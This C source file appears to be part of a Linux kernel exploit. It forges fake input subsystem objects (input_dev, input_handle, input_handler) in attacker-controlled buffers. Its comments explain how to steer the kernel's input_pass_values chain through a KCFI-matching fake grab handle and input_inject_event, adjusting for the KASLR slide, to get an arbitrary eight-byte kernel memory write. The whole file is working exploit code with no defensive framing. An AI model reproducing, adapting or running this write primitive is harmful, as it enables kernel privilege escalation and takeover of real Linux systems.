#include "fake.h"

static unsigned char g_idblob[KOZ_IDBLOB_SIZE];
static int g_idblob_on;

void koz_fake_idblob_set(const void *blob) {
    memcpy(g_idblob, blob, KOZ_IDBLOB_SIZE);
    g_idblob_on = 1;
}

static void put16(void *p, unsigned v) { memcpy(p, &v, 2); }
static void put32(void *p, unsigned v) { memcpy(p, &v, 4); }
static void put64(void *p, unsigned long long v) { memcpy(p, &v, 8); }

void koz_fake_direct(void *buf, size_t len, unsigned long long target) {
    unsigned long long evbit = 1ULL << EV_SYN;
    unsigned num_vals = 0;
    unsigned max_vals = 0x1000;
    unsigned char *b = buf;

    memset(buf, 0, len);
    put64(b + KOZ_IDEV_EVBIT, evbit);
    put32(b + KOZ_IDEV_NUM_VALS, num_vals);
    put32(b + KOZ_IDEV_MAX_VALS, max_vals);
    put64(b + KOZ_IDEV_VALS, target);
}

void koz_fake_grab(void *buf, size_t len, unsigned long long base) {
    unsigned long long evbit = 1ULL << EV_SW;
    unsigned long long swbit = 1ULL << 14;   /* SW_MUTE_DEVICE */
    unsigned long long grab = base + KOZ_UHID_DATA_OFF + KOZ_COFF_H;
    unsigned long long vals = base + KOZ_UHID_DATA_OFF + KOZ_COFF_E;
    unsigned num_vals = 1;                   /* E[0] = the pre-filled record */
    unsigned max_vals = 2;                   /* append + sync + pass(3) */
    unsigned char *b = buf;

    memset(buf, 0, len);
    put64(b + KOZ_IDEV_EVBIT, evbit);
    put64(b + KOZ_IDEV_SWBIT, swbit);
    /* The pad reports SW_MUTE_DEVICE=0, so seed the switch state at 1:
     * the single report then flips it and dispatches exactly one event,
     * i.e. exactly one 8 byte store at the armed target. */
    put64(b + KOZ_IDEV_SW, swbit);
    put64(b + KOZ_IDEV_GRAB, grab);
    put32(b + KOZ_IDEV_NUM_VALS, num_vals);
    put32(b + KOZ_IDEV_MAX_VALS, max_vals);
    put64(b + KOZ_IDEV_VALS, vals);
}

/* Anchor input_buf contents.  The chain the kernel walks is
 *
 *   input_pass_values(dev2k)
 *     -> dev2k->grab = H (anchor's fake input_handle, handle_events =
 *        input_handle_events_default, an exact KCFI type match)
 *     -> H->handler = P (fake input_handler, event = input_inject_event)
 *     -> input_inject_event(H, type, code, value) with H->dev = D
 *     -> D->evbit admits exactly the armed type, D->grab/event are NULL
 *     -> input_handle_event(D) -> input_event_dispose(D)
 *     -> D->vals[D->num_vals++] = {type, code, value}
 *
 * D->vals is an arbitrary kernel pointer, so the pre-filled record E
 * writes eight controlled bytes wherever the payload points it.  For
 * EV_ABS the kernel instead stores 4 bytes into absinfo[code].value, so
 * the absinfo base is shifted by -code*24 to keep the store on target;
 * abs_code also selects which of the uinput carrier's axes fired. */
void koz_fake_anchor_ex(void *buf, size_t len, unsigned long long base,
                        unsigned long long slide, unsigned long long target,
                        unsigned long long vals_target, unsigned etype,
                        unsigned ecode, int evalue, unsigned abs_code) {
    unsigned long long d = base + KOZ_UHID_DATA_OFF;
    unsigned long long p = d + KOZ_COFF_P;
    unsigned long long fake_dev = d + KOZ_COFF_D;
    unsigned char *b = buf;

    memset(buf, 0, len);
    put64(b + KOZ_COFF_H + KOZ_IH_DEV, fake_dev);
    put64(b + KOZ_COFF_H + KOZ_IH_HANDLER, p);
    put64(b + KOZ_COFF_H + KOZ_IH_EVENTS, KOZ_LINK_IHE_DEFAULT + slide);
    put64(b + KOZ_COFF_P + KOZ_IHANDLER_EVENT, KOZ_LINK_INJECT_EVENT + slide);

    put64(b + KOZ_COFF_D + KOZ_IDEV_EVBIT, 1ULL << etype);
    put64(b + KOZ_COFF_D + KOZ_IDEV_ABSBIT, 1ULL << abs_code);
    put64(b + KOZ_COFF_D + KOZ_IDEV_ABSINFO,
          target - (unsigned long long)abs_code * KOZ_IDEV_ABSINFO_SIZE);
    put64(b + KOZ_COFF_D + KOZ_IDEV_HLIST, fake_dev + KOZ_IDEV_HLIST);
    put64(b + KOZ_COFF_D + KOZ_IDEV_HLIST + 8,
          fake_dev + KOZ_IDEV_HLIST);
    put64(b + KOZ_COFF_D + KOZ_IDEV_EVENT, 0);
    put64(b + KOZ_COFF_D + KOZ_IDEV_GRAB, 0);
    put32(b + KOZ_COFF_D + KOZ_IDEV_EVENT_LOCK, 0);
    put32(b + KOZ_COFF_D + KOZ_IDEV_NUM_VALS, 0);
    put32(b + KOZ_COFF_D + KOZ_IDEV_MAX_VALS, 0x1000);
    put64(b + KOZ_COFF_D + KOZ_IDEV_VALS, vals_target);
    b[KOZ_COFF_D + KOZ_IDEV_INHIBITED] = 0;

    put16(b + KOZ_COFF_E, etype);
    put16(b + KOZ_COFF_E + 2, ecode);
    put32(b + KOZ_COFF_E + 4, (unsigned)evalue);

    if (g_idblob_on)
        memcpy(b + KOZ_COFF_IDBLOB, g_idblob, KOZ_IDBLOB_SIZE);
}

void koz_fake_anchor(void *buf, size_t len, unsigned long long base,
                     unsigned long long slide, unsigned long long target,
                     unsigned etype, unsigned ecode, int evalue) {
    koz_fake_anchor_ex(buf, len, base, slide, target, target, etype, ecode,
                       evalue, 0);
}
